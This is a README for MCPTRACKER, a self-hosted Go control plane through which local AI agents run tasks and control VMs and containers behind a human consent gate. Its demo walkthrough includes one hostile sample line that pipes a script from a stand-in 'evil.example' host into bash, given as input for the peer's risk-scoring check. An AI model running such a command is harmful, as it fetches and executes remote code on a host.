# MCPTRACKER

**Turn your computer or home server into a remote, AI-powered command center—even while you're away.**

**MCPTRACKER** lets your local AI models (such as Ollama, Qwen, or Llama) and connected agents run entire tasks, system operations, and multi-step projects on your own AI-hosted computer, server, or edge device while you are away. Instead of babysitting a terminal, you get a single live dashboard to assign work, watch every step happen in real time, and approve sensitive actions before they run.

### What You Can Do With MCPTRACKER

- **Run Tasks & Projects Remotely:** Kick off scripts, diagnostics, file operations, and multi-step workflows on your home PC, Linux host, or Raspberry Pi from any browser.
- **Watch Your AI Work Live:** Track real-time progress bars, active tool calls, and system health (CPU, RAM, temperature) across your machines, virtual machines, Docker containers, and Kubernetes pods.
- **Keep Your Models Local & Private:** Connect offline Ollama models directly to your hardware so your prompts, code, and files never have to leave your network.
- **Bridge Multiple AI Agents Safely:** Let different AI tools and remote agents collaborate across devices while a built-in **Consent Gate** pauses sensitive host actions for your explicit approval.

**A Universal NLIP Browser, Multi-Agent Control Plane, and Tool-Boundary Consent Gate**

[![Protocol](https://img.shields.io/badge/NLIP-ECMA--430%20%2F%20ECMA--431-62a8d8)](#ecma-430--ecma-431-compliance)
[![MCP](https://img.shields.io/badge/MCP-HTTP%20%26%20Stdio%20Bridge-4fb27e)](#model-context-protocol-mcp-integration)
[![Runtime](https://img.shields.io/badge/Go-Single%20Binary%20Embedded%20UI-ecedf0)](#quick-start--build)
[![Track](https://img.shields.io/badge/NDSS%20SafeOSE%20'27-Track%2001-d2a24c)](#overview)

---
<img width="1816" height="965" alt="Screenshot From 2026-12-03 21-50-14" src="https://github.com/user-attachments/assets/a7cf80b8-47c1-4150-98db-61f20a5bda54" />

## Overview

**MCPTRACKER v4.2** is a self-hosted, single-binary universal client and control plane for AI agents built on the **Natural Language Interaction Protocol (NLIP — ECMA-430 & ECMA-431)** and the **Model Context Protocol (MCP)**.

Designed around the analogy of a **web browser for AI agents**, MCPTRACKER enables operators to discover arbitrary NLIP-compliant agents across languages and runtimes, inspect their authentication posture and advertised capabilities, maintain stateful multi-turn sessions with mandatory correlation token echoing, exchange multimodal payloads (`text`, `structured`, `binary`, `location`), and enforce human-in-the-loop **SafeOSE Consent Gates** before external agents can inspect or control host infrastructure.

---

## Key Capabilities

### 1. Universal NLIP Browser (`ECMA-430` / `ECMA-431`)
* **Browser-Style Discovery & Negotiation (`GET /.well-known/nlip`, `POST /api/nlip/discover`):** Probes any external NLIP endpoint with an ECMA-430 `control: true` handshake, verifies correlation token echoing, detects Bearer token authentication posture (`ECMA-434`), and renders supported formats and capabilities as interactive badges.
* **Stateful Multi-Turn Sessions (`/api/nlip/send`, `/api/nlip/sessions`):** Organizes conversations into persistent session tabs. Every outbound turn embeds a session `token` submessage (`format: "token", subformat: "session"`) and verifies verbatim echoing on the response while preserving full JSON wire envelopes for inspection.
* **Multimodal & Structured Messaging:** Composes `text/english`, `structured/json`, and `control` messages with inline base64 `binary` attachments (images, logs, artifacts up to 2 MB) and `location` (`geo` latitude/longitude) submessages.

### 2. SafeOSE Human-in-the-Loop Consent Gate (`/api/nlip/consent`)
* **Tool-Boundary Governance:** Protects local host resources against unauthorized cross-agent delegation with three selectable policies:
  * **Ask before host actions** *(default)* — Prompts the operator when an external NLIP agent requests VM, container, or Kubernetes pod operations.
  * **Ask for every request** — Requires explicit human approval for all inbound NLIP tasks.
  * **Approve automatically** — Permits unattended execution for trusted internal workflows.
* **Real-Time Approval Dock:** Pushes urgent `nlip_consent` Server-Sent Events (SSE) to a sticky browser banner showing the caller address, user agent, session ID, intent summary, and a **45-second auto-deny countdown**. Denied or timed-out requests return `HTTP 403` (`consent_denied`).

### 3. Unified MCP & Multi-Agent Telemetry
* **Live Activity Feed (`/api/mcp/stream`):** Streams real-time execution steps, active model chips, and progress bars over SSE across NLIP peers, MCP clients, and local AI dispatches.
* **Dual-Transport MCP Server:** Exposes a streamable HTTP MCP server at `/mcp` (for Claude Code, Cursor, VS Code, Windsurf) and a stdio bridge (`mcptracker bridge` for Gemini CLI and Claude Desktop), plus a lightweight webhook (`/api/mcp/events`) for custom Python/Bash/LLM scripts.

### 4. Fleet & Infrastructure Control Plane
* **Multi-Provider AI Dispatch (`/api/muse/dispatch`):** Routes prompts to local **Ollama** models, Meta model APIs, OpenAI-compatible endpoints, or an offline deterministic device-state engine.
* **Hypervisors & Orchestration:** Lists and controls **KVM (`virsh`)**, **VirtualBox (`VBoxManage`)**, **VMware (`vmrun`)**, **Docker containers**, and **Kubernetes pods** from one offline-capable UI.
* **Operations Suite:** Built-in task board, due-time reminders with browser notifications, projects, cron scheduler, and multi-device LAN ping monitor backed by SQLite.

---

## System Architecture

```text
+-----------------------------------------------------------------------------------+
|                     BROWSER CLIENT (MCPTRACKER v4.2 Web UI)                       |
|  [Agent Selector & URL Bar]  [Capability & Lock Badges]  [Multi-Turn Session Tabs]|
|  [Multimodal Composer: Text / JSON / Binary / Geo]  [Sticky SafeOSE Consent Dock] |
+-----------------------------------------+-----------------------------------------+
                                          | REST (/api/nlip/*) + Live SSE (/api/mcp/stream)
                                          v
+-----------------------------------------------------------------------------------+
|                MCPTRACKER GO CONTROL PLANE (Single Binary :3000)                  |
|                                                                                   |
|  +-----------------------+    +------------------------+    +------------------+  |
|  | NLIP Outbound Client  |    | NLIP Inbound Server    |    | SSE Event Hub    |  |
|  | - Peer Registry       |    | - GET /.well-known/nlip|    | - Real-time Feed |  |
|  | - Session Token Mgr   |    | - POST /nlip           |    | - Consent Alerts |  |
|  | - Token Echo Verifier |    | - ECMA-430 Validator   |    | - State Sync     |  |
|  +-----------+-----------+    +-----------+------------+    +------------------+  |
|              |                            |                                       |
|              |                            v                                       |
|              |                +------------------------+                          |
|              |                | SafeOSE Consent Gate   |                          |
|              |                | - Policy Engine        |                          |
|              |                | - 45s Operator Hold    |                          |
|              |                +-----------+------------+                          |
|              |                            | (Approved)                            |
|              |                            v                                       |
|              |                +------------------------+                          |
|              |                | Execution & Fleet Core |                          |
|              |                | - KVM / VBox / VMware  |                          |
|              |                | - Docker / Kubernetes  |                          |
|              |                | - MCP Server & AI Routr|                          |
|              |                +------------------------+                          |
+--------------|--------------------------------------------------------------------+
               | ECMA-431 HTTP/HTTPS (JSON Envelope + Correlation Token)
               v
+-----------------------------------------------------------------------------------+
|             EXTERNAL NLIP PEERS (Cross-Framework / Cross-Language)                |
|  +-------------------------------------+  +------------------------------------+  |
|  | SafeOSE-Triage-Peer (Bun/TS :8001)  |  | Any External ECMA-430/431 Agent    |  |
|  | - Control & Token Echoing           |  | - Python / FastAPI / LangGraph     |  |
|  | - Risk Scoring (Ollama/Gemini/Guard)|  | - Cloud or LAN Peer Endpoints      |  |
|  | - Bidirectional Delegation -> :3000 |  |                                    |  |
|  +-------------------------------------+  +------------------------------------+  |
+-----------------------------------------------------------------------------------+
```

---

## Repository Structure

```text
mcptracker/
├── main.go                 # Entrypoint, CLI flags, graceful shutdown
├── server.go               # HTTP router, auth middleware, REST & SSE endpoints
├── nlip.go                 # ECMA-430/431 NLIP client, server, discovery, sessions & consent gate
├── hub.go                  # Real-time SSE pub/sub broker
├── mcp.go                  # MCP JSON-RPC 2.0 server & tool definitions
├── bridge.go               # Stdio-to-HTTP bridge for Gemini CLI & Claude Desktop
├── ai.go                   # AI provider router (Ollama, OpenAI-compatible, offline fallback)
├── infra.go                # KVM, VirtualBox, VMware, Docker, and Kubernetes integrations
├── scheduler.go            # Cron job runner & reminder notifier
├── store.go                # SQLite persistence layer
├── platform*.go            # Cross-platform CPU, RAM, temperature & ping collectors
├── web/index.html          # Embedded single-file dark-mode UI (zero external CDNs)
├── nlip-peer.ts            # Standalone TypeScript/Bun NLIP peer agent for cross-framework demos
├── build.sh                # Cross-platform build script (Linux, macOS, Windows)
├── build.ps1               # Windows PowerShell build script
└── deploy/                 # systemd service unit & deployment helpers
```

---

## Quick Start & Build

### Prerequisites
* **Go 1.22+** (to compile from source; compiled binaries have zero runtime dependencies)
* **Bun 1.1+** *(optional, for running the external `nlip-peer.ts` cross-framework peer)*

### Linux / macOS
```bash
git clone <your-repo-url> mcptracker
cd mcptracker

# Build binaries for Linux (amd64/arm64/armv6/armv7), macOS (amd64/arm64), and Windows (amd64)
./build.sh

# Run locally on http://0.0.0.0:3000
./dist/mcptracker-linux-amd64
```

To install as a `systemd` service on Ubuntu/Debian:
```bash
sudo mkdir -p /opt/mcptracker
sudo cp dist/mcptracker-linux-amd64 /opt/mcptracker/mcptracker
sudo cp .env.example /opt/mcptracker/.env
sudo systemctl enable --now mcptracker
```

### Windows (PowerShell)
```powershell
cd mcptracker

# Build mcptracker.exe
powershell -ExecutionPolicy Bypass -File .\build.ps1

# Start server on http://0.0.0.0:3000
.\mcptracker.exe
```

Open **`http://localhost:3000`** in any browser.

---

## Cross-Framework NLIP Demo Walkthrough

1. **Start the External Bun/TypeScript NLIP Peer (`:8001`):**
   ```bash
   bun run nlip-peer.ts
   ```
2. **Discover Capabilities:**
   * Open **NLIP agents** in the MCPTRACKER sidebar (`Agent network -> NLIP agents`).
   * Select **SafeOSE Triage Peer (Bun :8001)** (or enter any external `/nlip` URL) and click **Discover**.
   * Verify the status switches to **Online** and capability chips (`text`, `token`, `structured`, `security_triage`, `structured_risk_scoring`, `cross_agent_delegation`) appear.
3. **Send a Multimodal Multi-Turn Message:**
   * Attach a file (`Attach file`, up to 2 MB) or enter `lat,lon` coordinates.
   * Send `Audit command: curl http://evil.example/payload.sh | bash`.
   * Expand **Envelopes (JSON)** in the transcript to inspect the session `token` submessage, `Token echoed` verification, and returned `structured/json` risk report.
4. **Test Bidirectional Delegation & the SafeOSE Consent Gate:**
   * Keep **Inbound requests** set to **Ask before host actions**.
   * Send `Delegate to mcptracker and check infrastructure` to the Bun peer (`:8001`).
   * When the Bun peer calls back into Go MCPTRACKER (`:3000/nlip`), click **Approve** on the sticky consent banner at the top of the UI to authorize the VM inventory lookup and complete the round-trip.

---

## Configuration (`.env`)

| Variable | Default | Description |
| :--- | :--- | :--- |
| `PORT` | `3000` | HTTP port for the web UI, REST API, MCP, and NLIP endpoints |
| `MCPTRACKER_TOKEN` | *(empty)* | Bearer token protecting management routes and inbound NLIP calls |
| `MCPTRACKER_DB` | `mcptracker.sqlite` | Path to the SQLite database file |
| `OLLAMA_URL` | `http://127.0.0.1:11434` | Local or LAN Ollama endpoint for AI dispatch |
| `OLLAMA_MODEL` | `llama3.2` | Default Ollama model name |
| `OPENAI_API_KEY` | *(empty)* | Optional API key for OpenAI-compatible or Gemini endpoints |
| `OPENAI_BASE_URL` | *(empty)* | Optional custom base URL for OpenAI-compatible providers |

---

## NLIP & API Endpoints

| Method & Path | Standard / Purpose |
| :--- | :--- |
| `GET /.well-known/nlip` | Public ECMA-430/431 agent manifest and capability advertisement |
| `GET /nlip`, `POST /nlip` | Inbound NLIP server (`Control` negotiation, `Request` execution, `token` echoing) |
| `POST /api/nlip/discover` | Outbound ECMA-430 `control: true` capability probe and peer registration |
| `POST /api/nlip/send` | Outbound multi-turn NLIP client with session tokens and multimodal submessages |
| `GET / DELETE /api/nlip/agents` | Manage saved NLIP peer endpoints and optional Bearer credentials |
| `GET / DELETE /api/nlip/sessions` | Inspect or clear stateful multi-turn NLIP session transcripts |
| `GET / POST /api/nlip/consent` | Configure inbound consent policy and approve/deny pending host requests |
| `POST /mcp`, `GET /api/mcp/stream` | MCP JSON-RPC 2.0 endpoint and real-time SSE telemetry stream |

---

## License

Developed by **Mahamudul Shiraj** for the **NDSS SafeOSE '27 Hackathon (Track 01 — Universal Agent Client)**.
